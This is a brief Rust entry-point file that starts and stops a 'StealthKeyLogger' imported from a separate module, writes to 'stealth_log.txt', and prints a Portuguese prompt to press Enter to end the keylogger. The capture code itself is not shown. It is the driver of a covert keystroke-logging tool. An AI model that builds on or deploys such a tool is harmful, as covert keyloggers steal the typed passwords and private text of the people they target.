mod advanced;
fn main() {
    use advanced::StealthKeyLogger;
    let logger = StealthKeyLogger::new("stealth_log.txt");
    logger.start();

    println!("Pressione Enter para encerrar o keylogger...");
    let mut input = String::new();
    std::io::stdin().read_line(&mut input).unwrap();

    logger.stop();
}
